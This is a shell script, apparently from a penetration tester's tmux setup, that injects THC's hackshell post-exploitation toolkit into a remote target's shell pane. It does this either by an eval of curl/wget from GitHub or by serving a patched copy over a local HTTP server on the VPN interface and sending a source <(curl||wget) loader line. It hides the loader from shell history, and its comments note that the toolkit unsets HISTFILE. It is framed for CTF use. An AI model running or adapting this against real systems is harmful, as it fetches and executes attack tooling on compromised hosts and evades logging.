#!/bin/sh
# Load hackshell onto the focused pane.
#
# Usage: tmux_hackshell-send.sh <pane_id> [mode]
#   mode = ctf     self-hosted over tun0 (default, no internet on target)
#   mode = online  fetch directly from github (target needs internet)
#
# In CTF mode:
#   1. Detect the tun0 (VPN) IP on the local workstation.
#   2. Patch hackshell's _HSURL to point at our local server, write .served.sh.
#   3. Serve the dir over HTTP, bound only to the tun0 IP.
#   4. Inject a source <(curl|wget) line into the pane.
#
# In online mode:
#   Just send the canonical THC one-liner to the pane.
#
# Override via env if needed:
#   HS_IFACE  interface to read the IP from   (default: tun0)
#   HS_PORT   local HTTP port                 (default: 8000)
#   HS_DIR    dir to serve                    (default: ~/.config/tmux/hs-www)
#   HS_NAME   source file inside HS_DIR       (default: hackshell.sh)

p="$1"
m="${2:-ctf}"
[ -n "$p" ] || exit 0

case "$m" in
  online)
    url="https://github.com/hackerschoice/hackshell/raw/main/hackshell.sh"
    tmux send-keys -t "$p" -l " eval \"\$(curl -SsfL $url 2>/dev/null||wget -qO- $url)\""
    tmux send-keys -t "$p" C-m
    tmux display-message "hackshell (online) -> pane $p"
    exit 0
    ;;
  ctf|"")
    ;;
  *)
    tmux display-message "unknown mode: $m"
    exit 1
    ;;
esac

IFACE="${HS_IFACE:-tun0}"
PORT="${HS_PORT:-8000}"
DIR="${HS_DIR:-$HOME/.config/tmux/hs-www}"
NAME="${HS_NAME:-hackshell.sh}"

# 1. tun0 IP
ip=$(ip -4 -o addr show "$IFACE" 2>/dev/null | awk '{print $4}' | cut -d/ -f1 | head -1)
[ -n "$ip" ] || { tmux display-message "[$IFACE] no IP - is the VPN up?"; exit 1; }

# 2. patch hackshell -> .served.sh with our URL baked into _HSURL
src="$DIR/$NAME"
out="$DIR/.served.sh"
[ -r "$src" ] || { tmux display-message "missing $src"; exit 1; }
served_url="http://$ip:$PORT/.served.sh"
sed "0,/^_HSURL=/s|^_HSURL=.*|_HSURL=\"$served_url\"|" "$src" > "$out" \
  || { tmux display-message "could not patch $src"; exit 1; }

# 3. start HTTP server if nothing is already listening on ip:port
if ! { ss -ltn 2>/dev/null || netstat -ltn 2>/dev/null; } | grep -q "$ip:$PORT "; then
  ( cd "$DIR" && setsid nohup python3 -m http.server "$PORT" --bind "$ip" >/dev/null 2>&1 & )
  sleep 0.4
fi

# 4. inject the loader (curl, wget fallback). Leading space keeps it out of
#    history on shells with HISTCONTROL=ignorespace; hackshell unsets HISTFILE anyway.
tmux send-keys -t "$p" -l " source <(curl -SsfL $served_url 2>/dev/null||wget -qO- $served_url)"
tmux send-keys -t "$p" C-m

tmux display-message "hackshell (CTF) -> pane $p  ($served_url)"
